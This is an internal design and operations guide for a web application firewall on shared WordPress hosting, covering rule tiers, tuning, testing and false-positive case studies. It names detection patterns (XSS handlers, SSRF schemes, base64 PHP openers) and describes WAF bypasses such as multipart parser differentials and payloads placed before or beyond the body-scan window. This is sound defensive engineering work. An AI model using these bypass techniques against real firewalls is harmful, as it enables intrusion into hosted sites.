# CFM WAF and Challenge-Clearance Boundary

The in-path WAF: what it checks, how to run and tune it, why its rules are
shaped the way they are. cfm-edge's engine runs the rules and says the verdict on a request; the edge's
Lua (`cfm_waf.lua`) asks it and does what it says. The rule list and each rule's default mode live in
`configs/cfm-waf.rules` ("Promoting a rule"), not here; `internal/webdetector/waf_rule_ids.go` is the
registry of the ids, which a test holds to that file. Read them with `cfm webtop waf rules` or
`GET /api/v1/waf/rules`. Autoblock of block-tier hits: `docs/waf-autoblock-design.md`.
CVE rules (10000+): `WAF_CVE.md`.

---

## Security principle

- **Challenge** is a bot/human gate. A solved `cfm_clearance` proves the client passed the gate.
- **WAF** is payload inspection. A clearance does **not** prove the request payload is safe.
- They complement each other. Clearance must skip repeated challenge gates; it must **never** skip exploit detection or block decisions.

Threat surface (shared hosting): outdated WordPress/Joomla/Drupal, vulnerable plugins, public upload handlers, admin AJAX/REST/XML-RPC, file managers, plugin/theme editors, backup/migration plugins, hijacked admin sessions. WAF inspection must continue post-clearance because authenticated attackers and stolen browser sessions are in scope.

---

## Severity model

Every WAF rule produces an action:

```
disabled (0) < logonly (1) < challenge (2) < challenge_v2 (3) < challenge_click (4) < block (5)
```

`_M.check` collects every match into a `hits` array and returns the strongest action. A `block` hit short-circuits later detectors (block is the cap; a `challenge_v2` hit does **not** short-circuit). Rule order no longer affects enforcement.

### The `challenge_click` mode

`challenge_v2`, and the solve must also **click the page's button**, whatever input it
reports: the first solve is asked (403, `result=v2_confirm confirm=arm v2_confirm_arm=waf`),
and its re-post passes only with the click. The same as cfm-web's "Challenge + click", asked
by a WAF rule (`confirmArm`, `challenge_v2.go`). For a rule that people hit too, but rarely,
and where a script should have more to do than wait: between `challenge_v2` and `block`.

- **Set it** as `"mode": "challenge_click"` (or by tag in `modes`) in `configs/cfm-waf.rules`,
  with `engine_min` 17, or per node as `RULE_<id> = challenge_click` in `[waf]`.
- The mark is per IP and lives 15 minutes, like the v2 mark beside it: in that time **every**
  challenge the IP solves asks for the click, on any site of the node. A verified good bot is
  not spared, as under any mark.
- A client with a clearance is not asked again: as at `challenge_v2`, its hit is logged, or a
  block in the high-risk families.
- It never bans. No rule ships at it. Where a rule has a cap of its own it stays: 501 is
  `auth_burst_direct_mode` (`challenge_v2`) at most for a direct client.

### The `challenge_v2` tier

A challenge-tier mode with teeth at verify time. The edge serves the **same**
challenge page as `challenge`; the `ip_push` carries the verbatim
`challenge_v2`, and the daemon records a **per-IP** rung mark (15 min,
`challengeV2MarkTTL`). A solve from that IP is scored for passive headless
evidence (`challenge_v2.go` D5), and a failing score earns **no clearance**
(`result=v2_reject`, retry-able). **Real-input rescue:** a failing solve with
pointer input, no certain tell (webdriver / headless UA) and a score of at
most 100, not counting linux_sw's / mac_sw's share (so at most 120 for a
desktop Linux or Mac solve) nor os_lie's, passes as `result=solved` with `v2_rescued=input`; a higher score is
never rescued.

The mark is per IP because the pushed decision is: cfm.lua serves the
challenge on every web host the IP visits. For its 15 minutes it withholds the
good-bot waiver on every web host of the IP and arms every web solve from it,
also one answering a challenge the WAF did not impose (`v2=mark` beside
`src=vhost:…` is expected). It is read for **web-scope** verifies only: a
panel-port solve releases nothing, a passing web solve releases the IP on
every host. The scope comes from `X-CFM-Panel-Port` / `X-Forwarded-Port`,
stamped by the panel listeners and cleared by the web `/__cfm_verify`
locations (`TestVerifyLocations_*`).

- **Set or revert per rule** in `[waf]` of `detectors.conf` (see "A node's own
  settings"): `RULE_<id> = challenge_v2`,
  or `challenge` to step one rule back. The whole challenge tier ships at
  `challenge_v2`: a v1 challenge is a paper wall to a JS-capable bot, and v2
  costs a real human nothing (absence never convicts). That includes 102
  (bypass-list crawlers never reach the WAF; FP case 1: narrow the rule, do
  not move it back down) and 201 (score ≥ 99 still hard-blocks). Watch
  `detection_history type=challenge_v2_reject` for a rule that rejects
  legitimate solvers.
- **Wire and autoblock.** The bridge decision stays plain `challenge`.
  `waf_security` feeds on `action=block` only, so this tier never bans. One
  push per IP and family per minute (`should_push`) covers every web host.
- **Reading the logs.** `cfm.waf.log` has `"action":"challenge_v2"`; the solve
  in the challenges log (`cfm.challenges.json.log`) has `"hs":<score>` and `"v2":"mark"`. One grain is named,
  by precedence `fp` > `geo` > `vhost` > `mark`, so the same solve can read
  `v2=vhost` / `v2=fp` / `v2=geo` with identical teeth. `hs=0` is a **pass**
  (no tell fired), not "humanity proved".
- **`v2=` absent after a `challenge_v2` hit — check in this order.** First
  `CHALLENGE_V2_PASSIVE`: with the rung off there is no `hs=` either, and
  nothing else is wrong. With `hs=` present the mark is missing: a panel-scope
  verify (`:2083`/`:2087`/`:2096`, by design); a solve after the 15 min TTL; or
  the mark store hit its cap and failed open, silent except for one
  `[challenge_v2] per-IP WAF mark store full` daemon log line per episode. It
  happens in storms: grep for it before blaming the push.
- **Kill switches** (`[webdetector]`): `CHALLENGE_V2_PASSIVE=0` (the edge then
  behaves as plain `challenge`), `CHALLENGE_V2_INPUT_RESCUE=0`.
- Post-clearance conversion treats it as `challenge`; TTL is the challenge
  TTL. The panel-port gate (`cfm_panel.lua`) enforces block only, so a
  `challenge_v2` rule is observe-only on `:2083/:2087/:2096`.
- **Version skew.** A CFM older than 2026-09-22 maps `challenge_v2` to
  `disabled`: setting it before upgrading **silently turns the rule off**. New
  Lua with an old daemon (mid-upgrade) challenges but leaves no mark or log.
  Upgrade first, then set the tier.


Return shape: `(hit, reason, ttl, action, hits, waf_rule_id)`. The first four are the original API; `hits` is per-rule diagnostics; `waf_rule_id` is the strongest rule's stable numeric ID (see [Rule IDs](#rule-ids) below).

---

## Operating the WAF

This section is for the operator running the WAF in production. After landing
a new detector or after a stretch of production traffic, the question is
always: are these rules catching real attacks without flagging legit users?
The hit-rate aggregator is what makes that question answerable with data,
not eyeballing.

### Reviewing hit-rates

Run weekly. The window matters — a week of traffic gives a stable rate even
on low-volume vhosts.

```bash
cfm webtop waf hit-rates --hours 168                  # last 7 days, all hosts
cfm webtop waf hit-rates --hours 168 --host site.com  # one vhost
cfm webtop waf hit-rates --hours 168 --hint ok_to_promote  # only candidates
cfm webtop waf hit-rates --json                       # machine-readable
```

Output is one row per registered rule with a `promotion_hint` column. Read
the hint, look up the rule, decide what to do:

| Hint | Condition | Operator action |
|---|---|---|
| `ok_to_promote` | hits > 0 AND rate < 0.01% | Safe to promote one mode level. |
| `silent` | inspected > 0 AND hits == 0 | Verify the rule isn't broken before promoting. Run a known-positive sample (see "Testing a rule fires" below). If it fires, leave at logonly and wait. If not, debug. |
| `review` | 0.01% ≤ rate < 1% | Investigate FP candidates in `cfm.waf.log` before promoting. Tighten the rule or add per-vhost exclusions for noisy hosts. |
| `noisy` | rate ≥ 1% | Clear FP source. Either tighten the detector or add per-vhost exclusions. Don't promote. |
| `n_a` | inspected == 0 | Insufficient data — wait for the flusher (~1 minute) or for traffic. |

### Promoting a rule

There is no CLI to change a rule's mode. It stands in one place, the rule's own entry in
`configs/cfm-waf.rules`:

```json
{"id": 702, "name": "rule_c2_tunnel", "mode": "challenge_v2",
 "modes": {"RENTRY": "block"}, "hold": true, …}
```

- `mode`: `disabled`, `logonly`, `challenge_v2` or `block`.
- `modes`: the mode of a hit by its tag, where
  one part of a rule is ready and another is not. A tag at or under the rule's `mode` is a
  cap: it stays there on a node that raises the rule. One above it follows a node that
  lowers the rule.
  A tag is what stands behind the family in the reason (`WAF_C2:TUNNEL:RENTRY`). Limits
  that are not by tag are cfm-edge's (`modules/cfm_waf/src/judge.rs`): 201 from a score of 99 and on a secret's path
  (block), 404 for a logged-in visitor of wp-admin (its challenge), 333 (never above 329), 416 in a multipart body (`php_file_body_multipart_mode`),
  418's fields and calls, 438 on admin-ajax / admin-post, 501 for a direct client
  (`auth_burst_direct_mode`), 510's `HIDDEN_METHOD`, 607, 10011's burn-in tags, 10028 off
  the cart routes, 10036's `_HOOK` tags, 10042 for a logged-in visitor, 10045's `TOKEN`.
- `hold`: a block is a 403 without a ban (`RULE_<id> = 1` in `[waf_security]` arms it on a
  node). Its hit is recorded behind every armed block.
- `cfm`: how the hit is judged (cfm-edge's `NATIVE-WAF-DECIDE.md`). `pos` is the rule's place, a number of its own: a block
  ends the list, so the rules behind it are not asked, and the first of the strongest hits is the headline, which decides who is
  banned. **A rule that bans goes below 5000**; from
  5000 stand those whose block does not (10018 and 10019 are there too: they never meet the ones that they would be behind); from 9000 those
  that are asked behind a block as well. `say` is the reason,
  where it is not the family and the tag. `not_on: installer` is for a rule on a body that stands down on the
  pages of a plugin's or theme's installer. What the file has no word for is written in `judge.rs`, by the rule's id, with a test.

**The verdict is cfm-edge's since 2026-12-30** (`cfm_waf_decide_v1`; before it `check()` in Lua: `edge-native/0021-waf-verdict`). One call
runs the rules, counts the logins, looks at more of a long body where the verdict needs it, and says every hit, the headline and what a
client who has solved a challenge gets. There is nothing behind it: a request without a verdict (no engine, or an older one still running)
passes, with `X-CFM-Action: waf_no_verdict`, `[cfm_waf] kind=waf_no_answer what=verdict` once a minute, and
`waf-native-rules` critical in `cfm edge check`. A request that makes the engine fall over is rule 614's instead.

After a change: `make waf-modes`, which writes the two files that the edge's Lua
(`cfm_waf_modes.lua`) and the daemon (`waf_modes_gen.go`) read, then a look at their diff.
CI fails when they are not what the rules file says.

#### A node's own settings

What one node does otherwise stands in `[waf]` of its `detectors.conf` (or of a file in `/etc/cfm/detectors.d/`):

```ini
[waf]
; disabled (or off) | logonly | challenge | challenge_v2 | challenge_click | block
RULE_402 = challenge
BLOCK_TTL_SEC = 60
```

It applies within seconds of the save, without a reload of the edge. What is not there is as it ships, and as it ships with every later version: cfm-edge has the defaults itself,
and the daemon hands it only the lines that the node has (`/var/lib/cfm/edge-node.policy`, its `w` lines). A line that is none of these, or has no value for it, changes nothing:
cfm-admin does not save it, the daemon's log says `[waf] … ignored`, and `cfm edge check` warns (`waf-settings`, which also lists what the node sets, and names a section such as `[WAF]` or `[waf_2]`, which nothing reads).

| Key | As it ships | What it is |
|---|---|---|
| `RULE_<id>` | `configs/cfm-waf.rules` | the rule's mode on this node. `RULE_<id>` in `[waf_security]` is another thing: whether its block bans |
| `WAF` | on | `off`: no WAF on any site of the node |
| `ENABLED` | 1 | 0: no line of the section counts, and the WAF runs as it ships. It does not turn the WAF off |
| `DEFAULT_TTL_SEC`, `BLOCK_TTL_SEC` | 600, 10 | how long a hit's decision holds |
| `AUTH_TTL_SEC`, `AUTH_WP_LOGIN_HEAD_TTL_SEC`, `AUTH_WP_LOGIN_NOUA_TTL_SEC` | 600 | the same for 501 and 502 |
| `AUTH_XMLRPC_MULTICALL_TTL_SEC`, `AUTH_XMLRPC_PINGBACK_TTL_SEC`, `XMLRPC_POST_TTL_SEC` | 1800 | for 510, 511, 512 |
| `AUTH_WINDOW_SEC`, `AUTH_BURST_THRESHOLD` | 20, 8 | 501: so many logins of a client in so many seconds |
| `AUTH_WP_LOGIN_HEAD_WINDOW_SEC`, `AUTH_WP_LOGIN_HEAD_THRESHOLD` | 20, 3 | 502 |
| `XMLRPC_POST_WINDOW_SEC`, `XMLRPC_POST_THRESHOLD` | 60, 6 | 512 |
| `AUTH_BURST_DIRECT_MODE` | challenge_v2 | the most that 501 does to a client without a proxy in front |
| `PHP_FILE_BODY_MULTIPART_MODE` | block | the most that 416 does in a multipart body |
| `BAD_UA_MIN_SCORE` | 4 | 201 |
| `XMLRPC_JETPACK_NETS` | Automattic's | where Jetpack calls from: IPv4 networks with a comma between two, or `none` |
| `WC_CART_CRAWL_REDIRECT` | 1 | 530 sends a crawler to the product |
| `PUSH_COOLDOWN_SEC` | 60 | the daemon hears of a client's same hit once in so long |
| `MAX_HEADER_LINES`, `MAX_HEADER_LINES_MODE` | 1000, logonly | how many header lines are read (at least 100), and what becomes of a request with more: `logonly` or `block`. 0: nobody minds |
| `BODY_SCAN_BUDGET_OTHER`, `_URLENCODED`, `_JSON`, `_XML`, `_MULTIPART` | 2048, 8192, 32768, 16384, 16384 | how much of a body the rules on the query and the body read, by its type; 32768 at the most |
| `BODY_SCAN_WIDE` | 32768 | how far the second look at a longer body goes; 0: none |

(Until 2027-01-02 this was a Lua program, `/etc/cfm/cfm_waf_config.lua`, which no node had. It is not read any more, and `cfm edge check` says so where one is left: `edge-native/0027`.)

Changing a mode for the fleet is a change of the rules file, as above.

**The playbook (don't skip steps):**

1. Land each new detector with mode `logonly`.
2. Wait at least one full week of production traffic.
3. Promote `logonly → challenge_v2` only if `promotion_hint == ok_to_promote`.
4. Wait at least one more week with no operator complaints.
5. Promote to `block` only if no operator complaints AND
   `promotion_hint == ok_to_promote`. A block promotion can arm the family's
   autoblock: decide that in the same change (CLAUDE.md §6).
6. Never go `logonly → block` directly (outside the exception below).
7. To switch a rule off on one node: `rule_<name> = "disabled"` in the file
   above.

**Exception: a CVE under active exploitation (a 0-day, an emergency).** The
playbook is for heuristics. A detector keyed on a named vulnerability's own
exploit marker (taken from a public PoC, the vendor patch or captured attack
traffic, never from memory: `WAF_CVE.md`) may ship straight at `block` (a 403)
or `challenge`, when a week of logonly would leave sites open to a live
exploit. The nft ban is decided apart from the edge action: an exact marker
may arm it; a leg that matches a shape or a size instead of the marker (a cut
body, a field legitimate traffic also sends) ships with the ban held per rule
(`HoldAutoblock`, `RULE_<id> = 0`), so a false positive costs one refused
request, not a banned visitor, or ships at `challenge` / `logonly`. Write the
evidence and the tier in the rule's CFG comment and its `WAF_CVE.md` row, and
read its hits after the first days as for any promotion. Examples: 10036,
10037, 10041 (block, ban held), 10011 (markers, armed) with 10042 (its
OVERSIZE size leg, ban held).

False positives become tuning data: adjust score, context, or family — don't
just disable the rule. Most of the time the right move is a per-vhost
exclusion (see [Per-vhost rule exclusions](#per-vhost-rule-exclusions))
rather than disabling globally.

### Testing that a rule fires

What a rule matches is cfm-edge's to test: a case by hand in its `modules/cfm_waf/tests`, and `make waf-corpus` there for whole
requests through a running edge with this CFM's rules (`BASE_DIR=` names every request whose answer a change changed). There is no offline
check in Lua any more.

### Testing the WAF from your own address (`WAF_TEST_IPS`)

To test a rule with real
requests through a node's edge (its real config, HTTP/2, chunked bodies,
cfm-edge's body facts), list the address you test from in that node's
`[webdetector] WAF_TEST_IPS` (exact addresses, at most 8; applies within
~15 s, no reload). For that address:

- the WAF runs as for anyone, and its 403s stand;
- every response the WAF checked carries `X-CFM-WAF`: the matched rules as
  `<id>:<action>`, the headline first (`401:block,402:block`), or `none`.
  No header means the WAF did not run for that request (a path or method it
  skips, an error, or an edge whose Lua predates the key);
- nothing stays behind. The bridge keeps no per-IP decision for it (its
  answer is the `IGNORE_IPS` one, so the block one sample earned cannot
  refuse the next), and records no history row, no autoblock event and no
  403 observation. The log-driven engine ingests none of its requests
  either: a run of attack samples counts toward no 403 / 404 / malpath
  threshold and no vhost-wide signal. Each hit is logged to `cfm.waf.log` with `"test":true`,
  without the per-(IP, family, tier) cooldown.

The bridge's answer for it is the `IGNORE_IPS` one for the whole decision,
not only the per-IP part. A test address also passes the edge ban, the
proxied-client IP filter, client policies, traffic rules and vhost (lockdown
included) challenges, on the panel ports too. An edge that cached an allow for
it keeps that answer up to `EDGE_OK_IP_TTL` after you remove the address.
What the edge does after the WAF still runs. ClamAV still scans its uploads,
so an EICAR or webshell sample still raises the infected-upload notification,
and inline mode refuses it (`clam_block`). `X-CFM-WAF` shows what the rules
matched; what was enforced can differ, for example a challenge converted to
logonly for a client holding a clearance. Test with POSTs or uncached paths
when the host is behind Cloudflare: a cache rule that ignores
`Cache-Control` could store the header with the page.

It is not `IGNORE_IPS`: the edge exempts an ignored address from everything,
the WAF included (`cfm.lua` Step 0a). It whitelists nothing else either. Other
detectors can still ban the address (ModSecurity at the origin, for one), so put
it in an nft allow as well (`cfm allow`, or the dyndns list). On an Imunify360
node, add it to Imunify's whitelist too:

```bash
imunify360-agent ip-list local add --purpose white <ip> --comment "cfm WAF test"
```

Imunify graylists an address whose requests trip its own WAF at the origin.
Its graylist then drops the address's port 443 in the filter table *after*
CFM's DNAT. The node stops answering that address altogether, even though
CFM's NAT rule runs first. This happened on virgo on 2026-12-17, during the
first test run.

Remove the address when the test is done.

### Investigating FPs in `cfm.waf.log`

Every WAF trigger writes one JSON object per line to `cfm.waf.log`, with
all fields needed for FP investigation: UA, Referer, Content-Type, ASN,
country, action, TTL, and the rule id.

```bash
# Hits for a specific rule
grep '"waf_rule_id":410' /var/log/cfm/cfm.waf.log | jq

# Hits with a specific reason family
grep '"reason":"WAF_DYN_INCLUDE' /var/log/cfm/cfm.waf.log | jq

# Last 24h of hits on a specific vhost
grep '"host":"example.com"' /var/log/cfm/cfm.waf.log | jq
```

---

## False-positive case studies

FP shapes seen in production: what the legitimate request looked like, why
the rule tripped, what shipped, and the lesson. This is the **anti-pattern
catalogue for new detectors**: every case passed the tests and the rollout
playbook and was caught only by reading real traffic. Add a case when a new
FP shape changes a rule.

### Catching methodology (what the repeats look like)

1. **Collect a representative window** (a few days, all servers) of raw
   `cfm.waf.log` JSON. The forensic fields (`ua`, `referer`, `ct`,
   `asn_name`, `country`) tell "scraper on a residential proxy" from "real
   user on a Greek ISP". The fleet-history API strips them and truncates per
   agent: fine for dashboards, not for FP hunting.
2. **Aggregate by `(reason, host, ASN, UA family)`.** One (host, ASN) pair
   dominating a rule's hits is a candidate. A residential ISP in the home
   country (Greek ASNs are our litmus) with a modern UA is a stronger one.
3. **Read the URI and Content-Type.** Look for:
    - `data:` URIs or `;base64,` in the path (template artifacts)
    - `/wp-admin/` paths (admin tooling)
    - WordPress REST paths (`/wp-json/…`)
    - `multipart/form-data` (binary file uploads)
    - `application/x-www-form-urlencoded` without `charset=UTF-8` (legacy
      ISO-8859-x / windows-125x form posts)
    - bare-IP `host` headers
4. **Replay the patched detector against the original log.** A short harness
   re-running the rule's Lua over the captured URI + body gives the
   before/after FP count without waiting for a production window (examples in
   the test plans of PR #912 and PR #969).
5. **Stage the fix at the rule's current mode**, never tighter. Promotion is a
   separate decision gated on `cfm webtop waf hit-rates`.

### FP case 1 — `WAF_LONG_PATH` on `data:` URI / base64 template artifacts

**Shape:** 84 hits in 4 days, mostly AS32934 (Facebook) on two sites. Paths
like `/data:text/javascript,setTimeout(…` and
`/templates/…/css/data:image/svg+xml;base64,…`, plus `image/jpeg;base64,…`
from one Greek user's session.

**Why it tripped:** template output followed as a URL. Bricks Builder emits
`<script src="data:text/javascript,…">`, which `facebookexternalhit`
dereferences as a relative URL; SP Page Builder emits an unquoted
`url(data:…;base64,…)` in CSS; a broken `<img>` puts base64 in the path. The
rule ("one path segment ≥ 800 bytes = stuffed payload") had no notion of a
template artifact.

**Fix (PR #912):** rule 102 (then `detect_long_path_segment`) skips when the path contains
`;base64,` or `data:<type>/<subtype>[,;]` anywhere. Path-wide, because base64
contains `/` and splits into many segments. Loophole, accepted: prefixing
`;base64,` suppresses **only** this rule; RCE, traversal, SQLi and the base64
scorer still read the content. 84 → 3 (all 3 real).

**Lesson:** before a length or substring rule on the path, ask what a CMS
template can put in HTML that a crawler follows as a URL: inline `data:` URIs,
`srcset=` strings, unquoted `url(…)` in CSS.

### FP case 2 — `WAF_XSS` matching `onerror=` inside `creationError=`

**Shape:** a WordPress admin using WPML's translation editor:
`/wp-admin/edit.php?…&ateJobCreationError=101&jobId=63`.

**Why it tripped:** `detect_xss` (302, then in Lua) used a plain substring find for `onerror=`,
which sits inside `creati`**`onerror=`**. A real event-handler attribute is
preceded by a delimiter; the tests only used payloads that had one.

**Fix (PR #912):** anchor each handler on a word boundary (`%f[%w]`), keeping
the cheap plain `has()` precheck so clean requests pay no pattern cost.

**Lesson:** a token that is an English word or code fragment (`onerror=`,
`onload=`, `eval(`, `system(`) needs a word-boundary anchor, and a test with
the token inside a longer identifier.

### FP case 3 — `WAF_BAD_UTF8` on legitimate non-UTF-8 traffic

**Shape:** 772 hits in 4 days, all Greek residential users on Greek WordPress
shops: media uploads, post saves, plugin installs, a Facebook ad landing page.

**Why it tripped:** a port of Coraza's `validateUtf8Encoding`, but over the
whole args+body with all six tags (Coraza scopes it to `ARGS_NAMES` /
`ARGS_VALUES`). Legit traffic is not UTF-8: multipart bodies carry binary
files; pre-charset themes post ISO-8859-7 (`%D0` = "Π" reads as a lead byte
with no continuation); `facebookexternalhit` truncates URLs mid-escape.

**Fix:** report only the bypass tags `UTF8_OVERLONG`, `UTF8_SURROGATE`,
`UTF8_OUT_OF_RANGE` (plus `0xC0`/`0xC1` leads as overlong); PR #969, 772 → 0.
Then skip the body walk on `multipart/form-data`: JPEG SOF markers
(`0xFFC0`/`0xFFC1`) fired `UTF8_OVERLONG` on every product-photo save. URL,
args and non-multipart text bodies were still walked. A later 30-day review
found 2 hits, both FP: rule 611 shipped `disabled`, and was removed on
2026-12-27 ("Rules removed").

**Lesson:** "not UTF-8" is not "attack". Report only bypass primitives
(overlong, surrogate, out-of-range, RFC-3629-forbidden leads).

### FP case 4 — `WAF_SSRF:SSRF_FTP` on WP All Import admin pages

**Shape:** one Greek admin on
`/wp-admin/admin.php?page=pmxi-admin-manage&id=11&action=options`.

**Why it tripped:** WP All Import (and WPvivid, UpdraftPlus, BackWPup) store
`ftp://` URLs as configuration, and the settings page echoes them back.

**Fix (PR #969):** on `^/wp-admin/`, suppress the `SSRF_FTP` tag only. FILE,
GOPHER, DICT, LDAP, TFTP, STRATUM, SFTP and the IP-obfuscation tags still
fire there.

**Lesson:** before adding a scheme, check whether top WordPress / Joomla /
Drupal / Magento plugins store it as config. `ftp://`, `sftp://`, `s3://` are
likely; `gopher://`, `dict://`, `file://` are not.

### FP case 5 — `WAF_PHP_ENCODED_OPENER` on WPCode snippet saves

**Shape:** two Greek admins saving PHP snippets in WPCode
(`admin.php?page=wpcode-snippet-manager`, `admin-ajax.php`).

**Why it tripped:** WPCode (and Code Snippets, Insert PHP Code Snippet)
serialise the snippet in base64, so the body holds `PD9waHA…`, base64 of
`<?php`. The rule looks for encoded openers as a smuggling signal.

**Fix (PR #969, then audit F11):** 437 / 438 are suppressed on `/wp-admin/*`,
where cookie auth gates the admin tooling. F11 found that assumption wrong
for `admin-ajax.php` and `admin-post.php`: they serve `nopriv` actions
pre-auth. The edge cannot tell a WPCode save from a nopriv attack (both are
base64 `<?php`; the WP cookie is spoofable), so enforcing there would repeat
this case. The split: 437 (JS `\x` hex) stays suppressed on all `/wp-admin/`;
438 (base64) is **`logonly`** on those two pre-auth endpoints (a logonly hit
never reaches autoblock, which ingests `action=block` only) and suppressed on
the rest of `/wp-admin/`. Elsewhere 438 is `block` and armed. Watch rule 438
on an admin-ajax URI to separate attacks from WPCode noise before any change.

**Lesson:** a body rule for code shapes (PHP openers, SQL keywords, JS calls)
needs an answer for "which admin tooling writes this?": `/wp-admin/`,
phpMyAdmin, Adminer, Joomla administrator, cPanel File Manager, DirectAdmin,
theme/plugin editors.

### FP case 6 — `WAF_UPLOAD_CONTENT:UPLOAD_PHP_TAG` on WP migration-plugin imports

**Shape:** repeated `block` (rule 402) on
`POST /wp-admin/admin-ajax.php?action=WMW_import` from one Greek admin with a
live wp-admin session, Referer `admin.php?page=WMW_import`. The Website
Migration plugin uploads a whole-site backup as a ~90-minute stream of
chunked `multipart/form-data` POSTs, each large enough to spool to disk
(`client_body_temp`).

**Why it tripped:** a WordPress backup *is* PHP source, so the chunks carry
literal `<?php`. Rule 402 deliberately has no admin-ajax carve-out (upload
exploits land there), and the legit-PHP-upload allowlist
(`is_known_legit_php_upload_endpoint`) knows only the installer endpoints.
`UPLOAD_CONTENT` is autoblock-armed, so a customer mid-migration can also
earn a 6 h nft ban.

**Fix: operator-side, temporary, rule-scoped exclude** for the length of the
migration. The operator knows a migration is running; the edge cannot:

```
cfm webtop waf exclude add    /wp-admin/admin-ajax.php --type path --rule 402 --scope mtgtravel.gr
# ... run the import, then remove exactly what you added:
cfm webtop waf exclude remove /wp-admin/admin-ajax.php --type path --rule 402 --scope mtgtravel.gr
```

`--scope <vhost>` pins it to the one site; without it the path+rule exclude
applies on every vhost. A full-site backup also tends to trip 305
(`php://input` strings, runs before 402), 301 (a SQL dump) and 329
(serialized objects; a 329 exclude also covers rule 333, the same object
sent with a WordPress login cookie): add them to the same temporary exclude
(`--rule 402 --rule 305 --rule 301 --rule 329`) and remove them all after.
Every other rule, path and vhost keeps full inspection. The cfm-admin WAF
excludes card does the same add/remove.

**Rejected: an automatic `action=`-keyed carve-out.** A draft keyed on
`action=WMW_import` shipped on the branch and was reverted after adversarial
review. It is unsound for two independent reasons:

1. **Parser differential.** admin-ajax dispatches on `$_REQUEST['action']`,
   and a POST-body `action` overrides the query (`request_order=GP`, last
   duplicate wins). A matcher must rebuild PHP's `parse_str` + rfc1867 in
   Lua, and review found four request differentials against real PHP where
   the matcher saw `WMW_import` and PHP dispatched an attacker's
   `wp_ajax_nopriv_*` handler: an in-data fake `--boundary--`, a decoy
   `filename=` in another part, a bare-`LF` header terminator, an all-`LF`
   body. Each exploited a walker that failed open on ambiguity.
2. **Windowed body vs full-body dispatch (fatal even with a perfect
   parser).** The edge reads the first `waf_body_max_len` (32 KB); PHP reads
   all of it, and real migration chunks are larger than the window. An
   attacker puts the webshell in the first 32 KB and `action=evil` past it.
   Granting when no conflicting action is visible is bypassed; failing closed
   on a truncated body denies every real migration. No fail direction is both
   safe and useful.

**Lesson:** chunked migration/backup imports (WMW, All-in-One WP Migration,
Duplicator, WPvivid) are a third "legitimately uploads PHP" shape, next to
installers and code editors. When an exemption would key on an
attacker-movable routing key (`$_REQUEST`-style) **and** the scanner sees
only a prefix of a body the backend reads in full, the answer is an
operator-driven, temporary exclude, not a detector carve-out.

### FP case 7 — `WAF_UPLOAD_CONTENT:UPLOAD_PHP_TAG` on the String Locator file editor

**Shape:** `block` (402) on `POST /wp-json/string-locator/v1/save` from an
authenticated admin, Referer the plugin's editor. Blocked, the admin fell
back to cPanel File Manager.

**Why it tripped:** String Locator is an in-browser theme/plugin file editor.
Save POSTs the whole edited file (`functions.php` …), which starts with
`<?php`.

**Fix (in code, unlike case 6):** `is_known_legit_php_upload_endpoint`
(`cfm_waf_util.lua`) matches `^/wp%-json/string%-locator/`. Like every entry
there it stands down the body-PHP scanners on that path: 401, 402, 403, the
431, 434, 436 and 439 `WAF_BACKDOOR` body rules, 415 and 417. Every URI rule still runs, as do
414 (its own media allowlist) and 437/438 (their own `/wp-admin/` carve-out).

A site without pretty permalinks sends the same REST call as
`/index.php?rest_route=/string-locator/v1/save`. That form is **not** exempt:
`/index.php` is also the front controller of any other app on the account,
which may route on its own query or body fields (OpenCart `route=`, Joomla's
`option` / `task`, read from POST too). Keyed on `rest_route`, that app's
upload would skip every body-PHP and upload rule. A matching rule was built
and removed in review (2026-11-24). Such a site gets a rule-scoped exclude
(`--type path --rule <id> --scope host`).

**Residual of the path form.** An app that rewrites unknown paths to
`index.php` (Joomla with SEF URLs, Laravel, OpenCart with SEO URLs) answers
`/wp-json/string-locator/...` too, and can route that request on its own
fields with these rules off. Not closed yet: the allowlist would have to
exclude foreign routing fields, which it cannot name for every app.

**Why it is safe here and not in case 6:**
1. *Routing key.* On WordPress the REST path is what routes the request; no
   body field makes WP dispatch another handler, and it is in the request
   line, never past the body window. (Another app that answers the same path
   can route on its own fields: the residual above.)
2. *Reachability.* `/save` sits behind the plugin's `permission_callback`
   (`edit_themes` / `manage_options`), the same trust boundary as the
   installer and Code Snippets. admin-ajax also serves pre-auth `nopriv`
   handlers.

The edge does not, and cannot, authenticate the caller (a WP logged-in cookie
is HMAC-signed with per-site secrets the edge does not hold). It does not
need to: without the plugin the path 404s; an unauthenticated caller is
refused by the plugin; a holder of `edit_themes` can already write PHP with
the native theme editor.

**Lesson:** a path-keyed PHP-upload carve-out is safe only when the endpoint
enforces its own auth and standing down the body-PHP scanners grants nothing
an authorised user could not already do.

### FP case 8 — `WAF_BAD_UA` (201) challenging payment-gateway webhooks

**Shape:** Viva Wallet webhooks (`application/json`, no User-Agent, Accept or
Referer) to `…/viva_webhook.php` and
`/index.php?wc-api=wc_vivawallet&vivawallet=webhook` on three shops. ~440
payment notifications a day got a challenge, which a server-to-server POST
can never solve.

**Why it tripped:** 201 drops its NO_ACCEPT / NO_REFERER penalties on
machine-style endpoints, but two entries could
never match: the detector gets the decoded path only, so `/?wc-api=` matched
nothing, and `/webhook` needed a leading slash (`viva_webhook.php` has none).

**Fix (in code):** `webhook` matches anywhere in the path (the per-provider
entries it subsumes were removed). `is_front_controller_machine_query` (then
`is_wc_api_callback`) reads the query for a
non-empty `wc-api`, only on `…/` and `…/index.php`, so `?wc-api=1` on a probe
path relaxes nothing. Machine-style suppresses only the two +1 header
penalties; the empty-UA +2, the sensitive-file +4 and the score-99 scanners
still apply. 30-day check: ~15 non-Viva score-4 hits fleet-wide, none on a
path the new patterns match, pinned as negatives in
cfm-edge's `modules/cfm_waf/tests` (`heads.rs`, `fixtures/line_cfm.tsv`).

**Lesson:** a detector that sees only the decoded path cannot match a query
pattern; test each allowlist entry against the input the detector really gets.

**Follow-up (2026-12-04): the shape, not the path.** Two more gateways were
challenged the same way: TBI Bank's `/tbi_status_update_<n>.php` (a receiver
each shop names itself; qualityweb) and Viva's WooCommerce plugin on
`/index.php?rest_route=/wc_vivacom_smart/v1/payments_methods_endpoint`
(earth, ~120 in 2026-11). A path list cannot keep up with names a site
chooses, so two more inputs now count as machine-style:
- `?rest_route=` whose value is a route (starts with `/` or `%2F`), on `…/`
  and `…/index.php` only (the plain-permalink form of `/wp-json/`;
  `is_front_controller_machine_query` reads both keys). `rest_route=1` on
  another app's `/index.php` relaxes nothing.
- A JSON body (POST / PUT / PATCH, `application/json` or `+json`) to a NAMED
  Host. A bare-IP Host in any spelling (trailing dot, IPv4-mapped IPv6) or a
  missing Host does not qualify.

